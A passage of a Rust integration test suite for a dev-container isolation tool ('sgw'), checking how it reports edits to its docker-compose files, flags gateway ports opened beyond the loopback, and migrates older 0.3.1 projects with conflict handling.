fn real_cmd(f: &Fixture, docker: &Path, args: &[&str]) -> (Option<i32>, String, String) {
    let mut all = vec!["--no-tty"];
    all.extend(args);
    let out = sgw(f, &all)
        .env("FAKE_REAL_DOCKER", docker)
        .env(
            "FAKE_CONFIG_FILES",
            "docker-compose.yml,docker-compose.relay.yml,compose.local.yml",
        )
        .env("FAKE_PER_SERVICE", "1")
        .env("USER", "alice")
        .env_remove("SEKIMORE_SECRET_ENV")
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    (out.status.code(), stdout, stderr)
}

/// The lines of the diff sgw said.
fn diff_lines(said: &str) -> Vec<&str> {
    said.lines()
        .filter(|l| l.starts_with("  + ") || l.starts_with("  - "))
        .collect()
}

/// The project's sgw docker-compose.yml with `from` made `to`.
fn edit_compose(f: &Fixture, from: &str, to: &str) {
    let p = f.project.join(".devcontainer/docker-compose.yml");
    let text = std::fs::read_to_string(&p).unwrap();
    assert!(text.contains(from), "{from}");
    std::fs::write(&p, text.replace(from, to)).unwrap();
}

#[test]
fn a_project_sgw_wrote_here_unchanged_asks_nothing() {
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    init_here(&f);
    for cmd in [&["restart"][..], &["recreate", "--no-unlock"]] {
        let (code, stdout, stderr) = real_cmd(&f, &docker, cmd);
        assert_eq!(code, Some(0), "{cmd:?}: {stdout}{stderr}");
        assert!(
            !stderr.contains("weaken isolation") && !stdout.contains("weaken isolation"),
            "{cmd:?}: {stdout}{stderr}"
        );
    }
}

#[test]
fn a_project_sgw_wrote_here_with_its_port_edited_lists_the_port_only() {
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    init_here(&f);
    edit_compose(&f, "\"127.0.0.1:8080:8080\"", "\"8090:8080\"");
    let mut hashes = Vec::new();
    for cmd in [&["restart"][..], &["recreate", "--no-unlock"]] {
        let (code, stdout, stderr) = real_cmd(&f, &docker, cmd);
        assert_eq!(code, Some(1), "{cmd:?}: {stdout}{stderr}");
        assert_eq!(
            diff_lines(&stderr),
            [
                "  - sekimore-gw ports {\"host_ip\":\"127.0.0.1\",\"mode\":\"ingress\",\"protocol\":\"tcp\",\"published\":\"8080\",\"target\":8080}",
                "  + sekimore-gw ports {\"mode\":\"ingress\",\"protocol\":\"tcp\",\"published\":\"8090\",\"target\":8080}",
            ],
            "{cmd:?}: {stderr}"
        );
        assert!(!stderr.contains("compared with this version"), "{stderr}");
        hashes.push(approve_hash(&stderr));
    }
    // restart and recreate compare with the same baseline
    assert_eq!(hashes[0], hashes[1]);
}

#[test]
fn an_older_templates_lines_a_project_kept_are_listed_with_its_host_variable() {
    // a gateway mount and env_file from before 0.3 put back in sgw's file: the project's.
    // SEKIMORE_SECRET_ENV is read by no file of sgw's, so it is a host variable of the
    // project's; the ones sgw's files read are not listed
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    init_here(&f);
    edit_compose(
        &f,
        "      - ./config/squid:/etc/squid/templates:ro\n",
        "      - ./config/squid/squid.conf.template:/etc/squid/squid.conf.template:ro\n",
    );
    edit_compose(
        &f,
        "    ports:\n",
        "    env_file:\n      - ${SEKIMORE_SECRET_ENV:-/dev/null}\n    ports:\n",
    );
    let (code, stdout, stderr) = real_cmd(&f, &docker, &["restart"]);
    assert_eq!(code, Some(1), "{stdout}{stderr}");
    let lines = diff_lines(&stderr);
    assert!(
        lines.iter().all(|l| l.contains(" sekimore-gw volumes ")
            || *l == "  + (compose) host variable SEKIMORE_SECRET_ENV"),
        "{stderr}"
    );
    for l in [
        "  + (compose) host variable SEKIMORE_SECRET_ENV",
        "\"target\":\"/etc/squid/squid.conf.template\"",
        "\"target\":\"/etc/squid/templates\"",
    ] {
        assert!(stderr.contains(l), "{l}: {stderr}");
    }
    for not in [
        "depends_on",
        "ports",
        "SEKIMORE_AGENT_SOCK",
        "DEVCONTAINER_ID",
        "COMPOSE_PROJECT_NAME",
        "compared with this version",
    ] {
        assert!(!stderr.contains(not), "{not}: {stderr}");
    }
}

/// The note under the list when no template sgw wrote here is known.
fn baseline_note() -> String {
    format!(
        "  (compared with this version's files ({}): this host has no record of sgw writing \
         these files here at the pins they have, so some of these may be sgw's own changes since)",
        env!("CARGO_PKG_VERSION")
    )
}

/// The host's record of the project, as an older sgw would have signed it: `files` (path, sha)
/// replace those of the record `sgw init` made here, signed with the host's key as
/// relay/src/host/hostkey.rs does (`record_mac`: HMAC-SHA256 over the length-prefixed parts
/// `sgw-record-v1` and the record's JSON, its fields in the struct's order).
fn sign_record(f: &Fixture, files: &[(&str, &str)]) {
    use hmac::{Hmac, KeyInit, Mac};
    let cfg = f._tmp.path().join("host-config/sgw");
    let key = std::fs::read(cfg.join("approvals.key")).unwrap();
    let dir = cfg.join("projects");
    let path = std::fs::read_dir(&dir)
        .unwrap()
        .map(|e| e.unwrap().path())
        .find(|p| p.extension().is_some_and(|x| x == "json"))
        .expect("the record sgw init made");
    let signed: serde_json::Value =
        serde_json::from_str(&std::fs::read_to_string(&path).unwrap()).unwrap();
    let r = &signed["record"];
    let mut shas = r["files"].clone();
    for (p, sha) in files {
        shas[*p] = serde_json::Value::String(sha.to_string());
    }
    let s = |v: &serde_json::Value| serde_json::to_string(v).unwrap();
    let record = format!(
        "{{\"root\":{},\"devcontainer_id\":{},\"files\":{},\"accepted_local\":{}}}",
        s(&r["root"]),
        s(&r["devcontainer_id"]),
        s(&shas),
        s(&r["accepted_local"])
    );
    let mut m = <Hmac<sha2::Sha256> as KeyInit>::new_from_slice(&key).unwrap();
    for part in [&b"sgw-record-v1"[..], record.as_bytes()] {
        m.update(&(part.len() as u64).to_be_bytes());
        m.update(part);
    }
    let mac = hex::encode(m.finalize().into_bytes());
    std::fs::write(&path, format!("{{\"record\":{record},\"mac\":\"{mac}\"}}")).unwrap();
}

/// A project 0.3.1's sgw wrote on this host: its files at 0.3.1's pins (docker-compose.yml
/// `compose`), and the host's record of them.
fn written_by_031(f: &Fixture, compose: &str) {
    init_here(f);
    project_031(f, compose);
    sign_record(
        f,
        &[
            (".devcontainer/docker-compose.yml", &sha(COMPOSE_031)),
            (".devcontainer/docker-compose.relay.yml", &sha(RELAY_031)),
        ],
    );
}

#[test]
fn a_project_031_wrote_here_unchanged_asks_nothing() {
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    written_by_031(&f, COMPOSE_031);
    for cmd in [&["restart"][..], &["recreate", "--no-unlock"]] {
        let (code, stdout, stderr) = real_cmd(&f, &docker, cmd);
        assert_eq!(code, Some(0), "{cmd:?}: {stdout}{stderr}");
        assert!(
            !stderr.contains("weaken isolation") && !stdout.contains("weaken isolation"),
            "{cmd:?}: {stdout}{stderr}"
        );
    }
}

#[test]
fn a_project_031_wrote_here_with_its_port_edited_lists_the_port_only() {
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    written_by_031(&f, &COMPOSE_031.replace("\"8080:8080\"", "\"8090:8080\""));
    let mut hashes = Vec::new();
    for cmd in [&["restart"][..], &["recreate", "--no-unlock"]] {
        let (code, stdout, stderr) = real_cmd(&f, &docker, cmd);
        assert_eq!(code, Some(1), "{cmd:?}: {stdout}{stderr}");
        assert_eq!(
            diff_lines(&stderr),
            [
                "  - sekimore-gw ports {\"mode\":\"ingress\",\"protocol\":\"tcp\",\"published\":\"8080\",\"target\":8080}",
                "  + sekimore-gw ports {\"mode\":\"ingress\",\"protocol\":\"tcp\",\"published\":\"8090\",\"target\":8080}",
            ],
            "{cmd:?}: {stderr}"
        );
        assert!(!stderr.contains("compared with this version"), "{stderr}");
        hashes.push(approve_hash(&stderr));
    }
    assert_eq!(hashes[0], hashes[1]);
}

#[test]
fn a_project_031_wrote_here_with_its_gateway_raised_is_compared_with_this_version() {
    // the record is of 0.3.1's files at 0.3.1's pins; the files now pin this version's gateway:
    // 0.3.1's Web UI on every address under it is asked, with the note
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    written_by_031(
        &f,
        &COMPOSE_031.replace(
            "sekimore-gw:0.3.1",
            &format!("sekimore-gw:{}", env!("CARGO_PKG_VERSION")),
        ),
    );
    for cmd in [&["restart"][..], &["recreate", "--no-unlock"]] {
        let (code, stdout, stderr) = real_cmd(&f, &docker, cmd);
        assert_eq!(code, Some(1), "{cmd:?}: {stdout}{stderr}");
        assert!(
            stderr.contains("  - sekimore-gw ports {\"host_ip\":\"127.0.0.1\""),
            "{cmd:?}: {stderr}"
        );
        assert!(stderr.contains(&baseline_note()), "{cmd:?}: {stderr}");
    }
}

#[test]
fn dev_naming_0_3_1_in_sgw_toml_where_this_host_wrote_this_version_is_still_asked() {
    // sgw wrote this version here (the host's record); dev rewrites sgw.toml to 0.3.1 with
    // 0.3.1's shas, and the files to 0.3.1's at 0.3.1's gateway: the Web UI off the loopback
    // is asked, not taken as sgw's
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    init_here(&f);
    project_031(&f, COMPOSE_031);
    for cmd in [&["restart"][..], &["recreate", "--no-unlock"]] {
        let (code, stdout, stderr) = real_cmd(&f, &docker, cmd);
        assert_eq!(code, Some(1), "{cmd:?}: {stdout}{stderr}");
        assert!(
            stderr.contains("  - sekimore-gw ports {\"host_ip\":\"127.0.0.1\""),
            "{cmd:?}: {stderr}"
        );
        assert!(stderr.contains(&baseline_note()), "{cmd:?}: {stderr}");
    }
}

#[test]
fn a_project_on_0_3_1_no_sgw_recorded_here_is_compared_with_this_version_and_says_so() {
    // no record on this host (0.3.1 kept none): this version's files, and the note
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    project_031(&f, &COMPOSE_031.replace("\"8080:8080\"", "\"8090:8080\""));
    let (code, stdout, stderr) = real_cmd(&f, &docker, &["restart"]);
    assert_eq!(code, Some(1), "{stdout}{stderr}");
    for l in [
        "depends_on",
        "  - sekimore-gw ports {\"host_ip\":\"127.0.0.1\"",
        "\"published\":\"8090\"",
        &baseline_note(),
    ] {
        assert!(stderr.contains(l), "{l}: {stderr}");
    }
}

/// What a 0.3.1 project changed as sgw did since (the Web UI narrowed to the loopback) is this
/// version's: listed, not moved, and the real Compose's comparison is meant to find it.
#[test]
fn migrate_takes_a_change_sgw_made_too_as_this_version_s() {
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    written_by_031(
        &f,
        &COMPOSE_031
            .replace("\"8080:8080\"", "\"127.0.0.1:8080:8080\"")
            .replace("    dns:\n      - 127.0.0.1\n", ""),
    );
    let (code, stdout, stderr) = real_cmd(&f, &docker, &["update", "--migrate"]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    assert!(
        stdout
            .contains("      services.sekimore-gw.ports: changed by you as sgw did since — NOT moved: this version's sgw file has the same change (the gateway's port stays on this host's loopback on both sides: not an isolation change, #785)\n"),
        "{stdout}"
    );
    let (code, stdout, stderr) = real_cmd(&f, &docker, &["update", "--migrate", "--apply"]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    assert!(
        stdout.contains("but for services.sekimore-gw.ports"),
        "{stdout}"
    );
    let local = std::fs::read_to_string(f.project.join(".devcontainer/compose.local.yml")).unwrap();
    assert!(!local.contains("8080"), "{local}");
}

/// #874: a 0.3.1 project that put the Web UI on its own loopback port (`127.0.0.1:8090:8080`)
/// while sgw changed its own line to `127.0.0.1:8080:8080`, and edited the Dockerfile and the
/// devcontainer name.
fn project_031_own_port(f: &Fixture) {
    written_by_031(
        f,
        &COMPOSE_031.replace("\"8080:8080\"", "\"127.0.0.1:8090:8080\""),
    );
    let dc = f.project.join(".devcontainer");
    std::fs::write(
        dc.join("Dockerfile"),
        "FROM ghcr.io/amakata/sgw-devcontainer-base:0.3.1\nRUN echo mine\n",
    )
    .unwrap();
    let dcj = dc.join("devcontainer.json");
    let text = std::fs::read_to_string(&dcj).unwrap();
    assert!(text.contains("\"Secure Dev Environment\""));
    std::fs::write(
        &dcj,
        text.replace("\"Secure Dev Environment\"", "\"example | Dev\""),
    )
    .unwrap();
}

/// The files of the project, by path, to tell what a run wrote.
fn project_files(f: &Fixture) -> Vec<(PathBuf, String)> {
    let mut out = Vec::new();
    let mut dirs = vec![f.project.clone()];
    while let Some(d) = dirs.pop() {
        for e in std::fs::read_dir(&d).unwrap() {
            let p = e.unwrap().path();
            if p.is_dir() {
                dirs.push(p);
            } else {
                let bytes = std::fs::read(&p).unwrap_or_default();
                out.push((p, sha(&String::from_utf8_lossy(&bytes))));
            }
        }
    }
    out.sort();
    out
}

/// `docker compose config --format json` by the real Compose over the files devcontainer.json
/// lists in `dockerComposeFile`, as Dev Containers starts the stack.
fn listed_config(docker: &Path, dc: &Path) -> serde_json::Value {
    let dcj = std::fs::read_to_string(dc.join("devcontainer.json")).unwrap();
    let json: String = dcj
        .lines()
        .filter(|l| !l.trim_start().starts_with("//"))
        .collect::<Vec<_>>()
        .join("\n");
    let v: serde_json::Value = serde_json::from_str(&json).unwrap();
    let files: Vec<&str> = v["dockerComposeFile"]
        .as_array()
        .unwrap()
        .iter()
        .map(|f| f.as_str().unwrap())
        .collect();
    assert!(files.len() >= 3, "{files:?}");
    let mut c = Command::new(docker);
    c.args(["compose", "--project-directory"])
        .arg(dc)
        .args(["-p", "sgw-migrate-listed"]);
    for f in &files {
        c.args(["-f", f]);
    }
    let out = c
        .args(["config", "--format", "json"])
        .current_dir(dc)
        .output()
        .unwrap();
    assert!(out.status.success(), "{files:?}: {}", text(&out).1);
    serde_json::from_slice(&out.stdout).unwrap()
}

/// #874: the port both changed is a conflict, and the output gives the lines that keep the
/// project's; on the loopback on both sides it is not marked. The Dockerfile waits for
/// docker-compose.yml, and the devcontainer name moves all the same.
#[test]
fn migrate_moves_what_does_not_wait_for_a_conflict_and_says_how_to_keep_mine() {
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    project_031_own_port(&f);
    let dc = f.project.join(".devcontainer");
    let (code, stdout, stderr) = real_cmd(&f, &docker, &["update", "--migrate"]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    for want in [
        "      services.sekimore-gw.ports: changed by you and by sgw since — NOT moved: read the two; the lines below keep yours (the gateway's port stays on this host's loopback on both sides: not an isolation change, #785)\n",
        "        .devcontainer/compose.local.yml keeps yours with:\n          services:\n            sekimore-gw:\n              ports: !override\n              - 127.0.0.1:8090:8080\n      To keep yours: sgw update --migrate --take-mine services.sekimore-gw.ports --apply writes the lines shown in .devcontainer/compose.local.yml, and .devcontainer/docker-compose.yml as this version has it\n",
        // --apply --force would overwrite the Dockerfile that waits: not offered
        "      .devcontainer/docker-compose.yml stays an edit of sgw's file, and what waits for it stays too",
        "  .devcontainer/Dockerfile: NOT moved this time — Dockerfile.local takes its base from SGW_BASE in .devcontainer/docker-compose.yml, which stays an edit.",
        "  .devcontainer/devcontainer.json → .devcontainer/devcontainer.local.json\n      name: changed — moved\n",
    ] {
        assert!(stdout.contains(want), "missing {want:?} in {stdout}");
    }
    assert!(!stdout.contains("⚠ services.sekimore-gw.ports"), "{stdout}");
    assert!(!stdout.contains("--apply --force overwrites"), "{stdout}");
    assert!(!stderr.contains("Dockerfile.local takes"), "{stderr}");

    let toml_before = std::fs::read_to_string(f.project.join("sgw.toml")).unwrap();
    let compose_before = std::fs::read_to_string(dc.join("docker-compose.yml")).unwrap();
    let dockerfile_before = std::fs::read_to_string(dc.join("Dockerfile")).unwrap();
    let (code, stdout, stderr) = real_cmd(&f, &docker, &["update", "--migrate", "--apply"]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    assert!(
        stdout.contains("wrote .devcontainer/devcontainer.local.json"),
        "{stdout}"
    );
    assert!(
        stdout.contains("Next: resolve what stays an edit above"),
        "{stdout}"
    );
    // what does not wait is written: the name, devcontainer.json, and the compose.local.yml it
    // lists, which a 0.3.1 project lacks
    assert!(std::fs::read_to_string(dc.join("devcontainer.local.json"))
        .unwrap()
        .contains("example | Dev"));
    assert!(std::fs::read_to_string(dc.join("devcontainer.json"))
        .unwrap()
        .contains("compose.local.yml"));
    assert!(dc.join("compose.local.yml").is_file());
    // what waits is left: the compose, the Dockerfile, and their record
    assert!(!dc.join("Dockerfile.local").exists());
    assert_eq!(
        std::fs::read_to_string(dc.join("docker-compose.yml")).unwrap(),
        compose_before
    );
    assert_eq!(
        std::fs::read_to_string(dc.join("Dockerfile")).unwrap(),
        dockerfile_before
    );
    let toml = std::fs::read_to_string(f.project.join("sgw.toml")).unwrap();
    for line in toml_before
        .lines()
        .filter(|l| l.starts_with("\".devcontainer/docker-compose.yml\""))
    {
        assert!(toml.contains(line), "{toml}");
    }
    // the stack as Dev Containers starts it, every file devcontainer.json lists (the plugins file
    // a 0.3.1 project lacks too), is the project's still
    assert!(dc.join("docker-compose.plugins.yml").is_file());
    let v = listed_config(&docker, &dc);
    assert_eq!(
        v["services"]["sekimore-gw"]["ports"],
        serde_json::json!([{"mode":"ingress","host_ip":"127.0.0.1","target":8080,"published":"8090","protocol":"tcp"}])
    );

    // the run after it: the same conflict, now taken as the project's
    let (code, stdout, stderr) = real_cmd(
        &f,
        &docker,
        &[
            "update",
            "--migrate",
            "--take-mine",
            "services.sekimore-gw.ports",
        ],
    );
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    assert!(
        stdout.contains("      services.sekimore-gw.ports: changed by you and by sgw since — yours moved (--take-mine)"),
        "{stdout}"
    );
    assert!(!stdout.contains("NOT moved this time"), "{stdout}");
    assert!(!stdout.contains("stays an edit"), "{stdout}");
    let (code, stdout, stderr) = real_cmd(
        &f,
        &docker,
        &[
            "update",
            "--migrate",
            "--take-mine",
            "services.sekimore-gw.ports",
            "--apply",
        ],
    );
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    assert!(
        stdout.contains("docker compose config: the settings are the same"),
        "{stdout}"
    );
    assert!(stdout.contains("Next: sgw update --apply"), "{stdout}");
    let local = std::fs::read_to_string(dc.join("compose.local.yml")).unwrap();
    assert!(
        local.contains("    ports: !override\n    - 127.0.0.1:8090:8080\n"),
        "{local}"
    );
    assert!(dc.join("Dockerfile.local").is_file());
    let compose = std::fs::read_to_string(dc.join("docker-compose.yml")).unwrap();
    assert!(
        compose.contains("      - \"127.0.0.1:8080:8080\"\n"),
        "{compose}"
    );
    // one port, the project's: an !override, not an addition to sgw's
    let v = real_config(&docker, &dc);
    assert_eq!(
        v["services"]["sekimore-gw"]["ports"],
        serde_json::json!([{"mode":"ingress","host_ip":"127.0.0.1","target":8080,"published":"8090","protocol":"tcp"}])
    );
    assert_eq!(
        v["services"]["dev"]["build"]["dockerfile"],
        "Dockerfile.local"
    );
    let (_, stdout, _) = real_cmd(&f, &docker, &["update", "--offline"]);
    assert!(!stdout.contains("edited"), "{stdout}");
}

/// #874: `--take-mine` in one run: everything moves, and the real Compose has the project's port
/// alone; a path that is not a conflict stops it before anything is written.
#[test]
fn migrate_take_mine_moves_a_conflict_as_the_project_s() {
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    project_031_own_port(&f);
    let dc = f.project.join(".devcontainer");
    let before = project_files(&f);
    for bad in [
        "services.dev.dns",
        "services.sekimore-gw",
        "services.sekimore-gw.ports.0",
    ] {
        let (code, stdout, stderr) = real_cmd(
            &f,
            &docker,
            &["update", "--migrate", "--take-mine", bad, "--apply"],
        );
        assert_eq!(code, Some(1), "{bad}: {stdout}{stderr}");
        assert!(
            stderr.contains(&format!(
                "--take-mine {bad}: nothing you and sgw both changed"
            )),
            "{stderr}"
        );
        assert_eq!(project_files(&f), before, "{bad}: written");
    }
    let (code, stdout, stderr) = real_cmd(
        &f,
        &docker,
        &[
            "update",
            "--migrate",
            "--take-mine",
            "services.sekimore-gw.ports",
            "--apply",
        ],
    );
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    for f in [
        "Dockerfile.local",
        "devcontainer.local.json",
        "compose.local.yml",
    ] {
        assert!(dc.join(f).is_file(), "{f}: {stdout}");
    }
    let v = real_config(&docker, &dc);
    assert_eq!(
        v["services"]["sekimore-gw"]["ports"],
        serde_json::json!([{"mode":"ingress","host_ip":"127.0.0.1","target":8080,"published":"8090","protocol":"tcp"}])
    );
}

/// #874: one conflict taken where another is left is refused, naming the other, and nothing is
/// written; with both taken the file moves.
#[test]
fn migrate_take_mine_moves_a_file_only_with_each_conflict_taken() {
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    written_by_031(
        &f,
        &COMPOSE_031
            .replace("\"8080:8080\"", "\"127.0.0.1:8090:8080\"")
            .replace(
                "    name: gateway-data-${DEVCONTAINER_ID}\n",
                "    name: gateway-data-mine-${DEVCONTAINER_ID}\n",
            ),
    );
    let dc = f.project.join(".devcontainer");
    let before = project_files(&f);
    let ports = "services.sekimore-gw.ports";
    let (code, stdout, stderr) = real_cmd(&f, &docker, &["update", "--migrate"]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    for want in [
        "      services.sekimore-gw.ports: changed by you and by sgw since — NOT moved",
        "      ⚠ volumes.gateway-data.name: changed by you and by sgw since — NOT moved",
        "              name: gateway-data-mine-${DEVCONTAINER_ID}\n",
        "      To keep yours: sgw update --migrate --take-mine services.sekimore-gw.ports --take-mine volumes.gateway-data.name --apply writes",
        ".devcontainer/docker-compose.yml stays an edit of sgw's file",
    ] {
        assert!(stdout.contains(want), "missing {want:?} in {stdout}");
    }
    for apply in [false, true] {
        let mut args = vec!["update", "--migrate", "--take-mine", ports];
        if apply {
            args.push("--apply");
        }
        let (code, stdout, stderr) = real_cmd(&f, &docker, &args);
        assert_eq!(code, Some(1), "{args:?}: {stdout}{stderr}");
        assert!(
            stderr.contains(
                "--take-mine services.sekimore-gw.ports: .devcontainer/docker-compose.yml has \
                 other values you and sgw both changed, and it moves only with each of them \
                 taken. Add --take-mine volumes.gateway-data.name, or take none"
            ),
            "{args:?}: {stderr}"
        );
        assert_eq!(project_files(&f), before, "{args:?}: written");
    }
    // the dry run with both says how to apply them
    let both = [
        "update",
        "--migrate",
        "--take-mine",
        ports,
        "--take-mine",
        "volumes.gateway-data.name",
    ];
    let (code, stdout, stderr) = real_cmd(&f, &docker, &both);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    assert!(
        stdout.contains(
            "Pass the same to --apply: sgw update --migrate --take-mine \
             services.sekimore-gw.ports --take-mine volumes.gateway-data.name --apply"
        ),
        "{stdout}"
    );
    let (code, stdout, stderr) = real_cmd(
        &f,
        &docker,
        &[
            "update",
            "--migrate",
            "--take-mine",
            ports,
            "--take-mine",
            "volumes.gateway-data.name",
            "--apply",
        ],
    );
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    let v = real_config(&docker, &dc);
    let name = v["volumes"]["gateway-data"]["name"].as_str().unwrap();
    assert!(name.starts_with("gateway-data-mine-"), "{name}");
    assert_eq!(
        v["services"]["sekimore-gw"]["ports"][0]["published"],
        "8090"
    );
}

/// #874: `--take-mine` on a project with nothing of sgw's edited names nothing it found: refused.
#[test]
fn migrate_take_mine_with_nothing_edited_is_refused() {
    let f = fixture();
    let dir = f._tmp.path().join("mig-none-take");
    assert!(sgw(&f, &["init", dir.to_str().unwrap()])
        .output()
        .unwrap()
        .status
        .success());
    let (code, stdout, _) = migrate(&f, &dir, &["update", "--migrate"], &[]);
    assert_eq!(code, Some(0));
    assert!(stdout.contains("nothing to move"), "{stdout}");
    let (code, stdout, stderr) = migrate(
        &f,
        &dir,
        &[
            "update",
            "--migrate",
            "--take-mine",
            "services.x",
            "--apply",
        ],
        &[],
    );
    assert_eq!(code, Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains("--take-mine services.x: nothing you and sgw both changed"),
        "{stderr}"
    );
}

/// #874: the gateway's port published wider than the loopback is still marked, conflict or not.
#[test]
fn migrate_marks_a_port_off_the_loopback() {
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    written_by_031(
        &f,
        &COMPOSE_031.replace("\"8080:8080\"", "\"0.0.0.0:8090:8080\""),
    );
    let (code, stdout, stderr) = real_cmd(&f, &docker, &["update", "--migrate"]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    assert!(
        stdout.contains(
            "      ⚠ services.sekimore-gw.ports: changed by you and by sgw since — NOT moved: read the two; the lines below keep yours\n"
        ),
        "{stdout}"
    );
    assert!(
        stdout.contains("              - 0.0.0.0:8090:8080\n"),
        "{stdout}"
    );
}

/// The mount targets of `service` in a `docker compose config --format json`, each with its
/// source.
fn mounts(v: &serde_json::Value, service: &str) -> Vec<(String, String)> {
    v["services"][service]["volumes"]
        .as_array()
        .unwrap_or_else(|| panic!("{service}: {v}"))
        .iter()
        .map(|m| {
            (
                m["target"].as_str().unwrap().to_string(),
                m["source"].as_str().unwrap_or_default().to_string(),
            )
        })
        .collect()
}

/// The mounts sgw's relay file adds, by service: they survive what compose.local.yml says.
const RELAY_MOUNTS: &[(&str, &str)] = &[
    ("sekimore-gw", "/ssh-agent/agent.sock"),
    ("sekimore-gw", "/run/sekimore"),
    ("sekimore-gw", "/run/sekimore-sidecars"),
    ("dev", "/home/vscode/.ssh/sekimore"),
    ("dev", "/run/sekimore"),
];

/// #878: a 0.3.1 project's mounts move mount by mount: the gateway's extra mount and dev's
/// changed one as plain entries (never `volumes: !override`, which would drop the relay file's),
/// dev's removed one listed and back with sgw's file. The real Compose agrees, and the stack has
/// every mount the relay file adds.
#[test]
fn migrate_moves_volumes_by_target_and_keeps_the_relay_file_s() {
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    let compose = COMPOSE_031
        .replace(
            "      - gateway-data:/data\n",
            "      - gateway-data:/data\n      - ./extra:/extra:ro\n",
        )
        .replace(
            "      - pnpm-store:/pnpm-store\n",
            "      - type: bind\n        source: ../.pnpm\n        target: /pnpm-store\n",
        )
        .replace("      - docker-store:/var/lib/docker\n", "");
    assert_ne!(compose, COMPOSE_031);
    written_by_031(&f, &compose);
    let dc = f.project.join(".devcontainer");
    let (code, stdout, stderr) = real_cmd(&f, &docker, &["update", "--migrate"]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    for want in [
        "      ⚠ services.sekimore-gw.volumes./extra: added — moved\n",
        "      ⚠ services.dev.volumes./pnpm-store: changed — moved\n",
        "      ⚠ services.dev.volumes./var/lib/docker: removed — NOT moved: the local file can only add; it comes back with sgw's file\n",
    ] {
        assert!(stdout.contains(want), "missing {want:?} in {stdout}");
    }
    assert!(!stdout.contains("stays an edit"), "{stdout}");
    assert!(!stdout.contains("!override"), "{stdout}");
    let (code, stdout, stderr) = real_cmd(&f, &docker, &["update", "--migrate", "--apply"]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    assert!(
        stdout.contains(
            "docker compose config: the settings are the same with the moved files, but for \
             services.dev.volumes./var/lib/docker, listed above as NOT moved"
        ),
        "{stdout}"
    );
    let local = std::fs::read_to_string(dc.join("compose.local.yml")).unwrap();
    assert!(!local.contains("!override"), "{local}");
    assert!(
        local.contains("  sekimore-gw:\n    volumes:\n    - ./extra:/extra:ro\n"),
        "{local}"
    );
    assert!(
        local.contains(
            "    volumes:\n    - type: bind\n      source: ../.pnpm\n      target: /pnpm-store\n"
        ),
        "{local}"
    );
    assert!(!local.contains("docker-store"), "{local}");
    // the stack as Compose reads it now: the project's mounts, sgw's back, the relay file's
    let v = real_config(&docker, &dc);
    let (gw, dev) = (mounts(&v, "sekimore-gw"), mounts(&v, "dev"));
    for (svc, target) in RELAY_MOUNTS {
        let list = if *svc == "dev" { &dev } else { &gw };
        assert!(list.iter().any(|(t, _)| t == target), "{svc} {target}: {v}");
    }
    assert!(
        gw.iter()
            .any(|(t, s)| t == "/extra" && s.ends_with("/extra")),
        "{gw:?}"
    );
    assert!(gw.iter().any(|(t, _)| t == "/data"), "{gw:?}");
    assert!(dev.iter().any(|(t, _)| t == "/var/lib/docker"), "{dev:?}");
    let pnpm: Vec<_> = dev.iter().filter(|(t, _)| t == "/pnpm-store").collect();
    assert_eq!(pnpm.len(), 1, "{dev:?}");
    assert!(pnpm[0].1.ends_with("/.pnpm"), "{dev:?}");
}

/// #878, the run it was found on: a 0.3.1 project with the Web UI on `8090:8080`, an extra
/// gateway mount and its own Dockerfile. `--take-mine` of the port, then `--apply`, moves it all:
/// the port as the project's, the mount beside the relay file's, Dockerfile.local.
#[test]
fn migrate_take_mine_of_the_port_moves_a_project_with_its_own_gateway_mount() {
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    written_by_031(
        &f,
        &COMPOSE_031
            .replace("\"8080:8080\"", "\"8090:8080\"")
            .replace(
                "      - gateway-data:/data\n",
                "      - gateway-data:/data\n      - ./extra:/extra:ro\n",
            )
            .replace(
                "      - ./config/squid:/etc/squid/templates:ro\n",
                "      - ./squid-mine:/etc/squid/templates:ro\n",
            ),
    );
    let dc = f.project.join(".devcontainer");
    std::fs::write(
        dc.join("Dockerfile"),
        "FROM ghcr.io/amakata/sgw-devcontainer-base:0.3.1\nRUN echo mine\n",
    )
    .unwrap();
    // and an extension taken out of devcontainer.json, which stays an edit to move by hand
    let dcj = dc.join("devcontainer.json");
    let text = std::fs::read_to_string(&dcj).unwrap();
    assert!(text.contains("\"esbenp.prettier-vscode\""));
    std::fs::write(
        &dcj,
        text.replace("\"esbenp.prettier-vscode\"", "\"rust-lang.rust-analyzer\""),
    )
    .unwrap();
    let (code, stdout, stderr) = real_cmd(&f, &docker, &["update", "--migrate"]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    for want in [
        "      ⚠ services.sekimore-gw.ports: changed by you and by sgw since — NOT moved",
        "      ⚠ services.sekimore-gw.volumes./extra: added — moved\n",
        "      ⚠ services.sekimore-gw.volumes./etc/squid/templates: changed — moved\n",
        // #878 (a): the --take-mine line is the compose file's; devcontainer.json's change is
        // moved by hand, and --force would overwrite the Dockerfile that waits
        "      .devcontainer/devcontainer.json stays an edit of sgw's file: move what is NOT moved by hand. Not sgw update --apply --force yet: it would also overwrite what waits (below)\n",
